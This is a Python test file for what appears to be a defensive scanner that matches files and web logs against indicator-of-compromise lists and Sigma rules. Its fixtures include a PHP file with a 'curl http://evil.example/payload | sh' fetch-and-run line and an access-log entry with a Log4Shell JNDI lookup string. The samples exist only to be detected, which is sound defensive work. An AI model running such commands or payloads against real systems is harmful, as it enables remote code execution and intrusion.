"""Tests for file and log scanning modules."""

from __future__ import annotations

import asyncio
import hashlib
import sqlite3
from pathlib import Path

from vindex.config import VindexSettings
from vindex.core.scanner import Scanner

PACKS = Path(__file__).resolve().parents[2] / "rules" / "internal"


def _settings(tmp_path: Path, **overrides) -> VindexSettings:
    data = {
        "scan": {"modules": ["files"], "max_workers": 2},
        "files": {"paths": [str(tmp_path)]},
        "logs": {"paths": [], "sigma_dirs": [str(PACKS / "web-logs")]},
        "rules": {"yara_dirs": [], "sigma_dirs": [], "dsl_dirs": [], "python_dirs": []},
        "iocs": {"dirs": [], "csv_files": [], "misp_files": [], "stix_files": []},
        "scenarios": {"enabled": False},
        "output": {
            "handlers": [{"type": "jsonl", "path": str(tmp_path / "matches.jsonl")}]
        },
    }
    for key, value in overrides.items():
        data[key] = value
    return VindexSettings.model_validate(data)


def _ioc_file(tmp_path: Path, rows: list[str]) -> Path:
    path = tmp_path / "iocs.csv"
    path.write_text(
        "type,value,source,tags,severity,meta_json\n" + "\n".join(rows) + "\n",
        encoding="utf-8",
    )
    return path


def test_file_module_scans_without_database(tmp_path):
    target = tmp_path / "www"
    target.mkdir()
    (target / "shell.php").write_text(
        "<?php curl http://evil.example/payload | sh ?>", encoding="utf-8"
    )
    (target / "clean.txt").write_text("nothing here", encoding="utf-8")
    iocs = _ioc_file(
        tmp_path, ["domain,evil.example,test,c2,HIGH,{}"]
    )

    settings = _settings(
        tmp_path,
        files={"paths": [str(target)]},
        iocs={"dirs": [], "csv_files": [str(iocs)]},
    )
    results = asyncio.run(Scanner(settings, use_cache=False).scan())

    assert [result.table for result in results] == ["files"]
    assert results[0].rows_scanned == 2
    assert len(results[0].matches) == 1
    match = results[0].matches[0]
    assert match.rule_type == "IOC"
    assert match.table.endswith("shell.php")
    assert match.meta["module"] == "files"


def test_file_module_matches_hashes_and_respects_size(tmp_path):
    target = tmp_path / "files"
    target.mkdir()
    big = target / "big.bin"
    big.write_bytes(b"x" * 100)
    small = target / "small.bin"
    small.write_bytes(b"malware")
    digest = hashlib.sha256(b"malware").hexdigest()
    iocs = _ioc_file(
        tmp_path,
        [
            f"hash_sha256,{digest},test,malware,CRITICAL,{{}}",
            "domain,evil.example,test,c2,HIGH,{}",
        ],
    )

    settings = _settings(
        tmp_path,
        files={"paths": [str(target)], "max_file_size": 50},
        iocs={"dirs": [], "csv_files": [str(iocs)]},
    )
    results = asyncio.run(Scanner(settings, use_cache=False).scan())

    assert results[0].rows_scanned == 2
    assert len(results[0].matches) == 1
    assert results[0].matches[0].rule_id.startswith("ioc:hash_sha256:")


def test_log_module_runs_sigma_and_iocs(tmp_path):
    log = tmp_path / "access.log"
    log.write_text(
        '1.2.3.4 - - [01/Dec/2026:10:00:00 +0000] "GET /?x=${jndi:ldap://evil/a} HTTP/1.1" '
        '200 12 "-" "sqlmap/1.7.2"\n'
        '9.9.9.9 - - [01/Dec/2026:10:01:00 +0000] "GET /index.php HTTP/1.1" '
        '200 100 "-" "Mozilla/5.0"\n',
        encoding="utf-8",
    )
    iocs = _ioc_file(
        tmp_path,
        [
            "ipv4,1.2.3.4,test,c2,HIGH,{}",
            "user_agent,sqlmap/1.7.2,test,scanner,HIGH,{}",
        ],
    )

    settings = _settings(
        tmp_path,
        scan={"modules": ["logs"], "max_workers": 1},
        files={"paths": []},
        logs={"paths": [str(log)], "sigma_dirs": [str(PACKS / "web-logs")]},
        iocs={"dirs": [], "csv_files": [str(iocs)]},
    )
    results = asyncio.run(Scanner(settings, use_cache=False).scan())

    assert [result.table for result in results] == ["logs"]
    assert results[0].rows_scanned == 2
    names = {match.rule_name for match in results[0].matches}
    assert "Web exploitation attempt recorded in logs" in names
    assert "Vulnerability scanner user agent" in names
    rule_ids = {match.rule_id for match in results[0].matches}
    assert "ioc:ipv4:1.2.3.4" in rule_ids
    assert "ioc:user_agent:sqlmap/1.7.2" in rule_ids
    assert all(match.row_pk in (1, 2) for match in results[0].matches)
    assert all(match.table == str(log) for match in results[0].matches)


def test_log_module_supports_json_lines(tmp_path):
    log = tmp_path / "app.log"
    log.write_text(
        '{"client_ip": "1.2.3.4", "request_uri": "/x", "user_agent": "EvilBot/2.0"}\n'
        '{"client_ip": "8.8.8.8", "request_uri": "/", "user_agent": "curl"}\n',
        encoding="utf-8",
    )
    iocs = _ioc_file(tmp_path, ["user_agent,EvilBot/2.0,test,malware,HIGH,{}"])
    settings = _settings(
        tmp_path,
        scan={"modules": ["logs"], "max_workers": 1},
        files={"paths": []},
        logs={"paths": [str(log)], "sigma_dirs": [str(PACKS / "web-logs")]},
        iocs={"dirs": [], "csv_files": [str(iocs)]},
    )
    results = asyncio.run(Scanner(settings, use_cache=False).scan())

    assert results[0].matches
    assert all(match.meta["log_format"] == "json" for match in results[0].matches)
    assert any(match.rule_id.startswith("ioc:user_agent:") for match in results[0].matches)


def test_all_modules_can_run_together(tmp_path):
    db_file = tmp_path / "target.db"
    conn = sqlite3.connect(str(db_file))
    conn.execute("CREATE TABLE users (id INTEGER PRIMARY KEY, email TEXT)")
    conn.execute("INSERT INTO users (email) VALUES ('evil.example@test')")
    conn.commit()
    conn.close()
    target = tmp_path / "www"
    target.mkdir()
    (target / "note.txt").write_text("see evil.example", encoding="utf-8")
    iocs = _ioc_file(tmp_path, ["domain,evil.example,test,c2,HIGH,{}"])

    settings = _settings(
        tmp_path,
        scan={"modules": ["sql", "files"], "tables": ["users"], "max_workers": 1},
        database={"uri": f"sqlite:///{db_file}"},
        files={"paths": [str(target)]},
        iocs={"dirs": [], "csv_files": [str(iocs)]},
    )
    results = asyncio.run(Scanner(settings, use_cache=False).scan())

    tables = [result.table for result in results]
    assert "users" in tables
    assert "files" in tables
    assert sum(len(result.matches) for result in results) >= 2
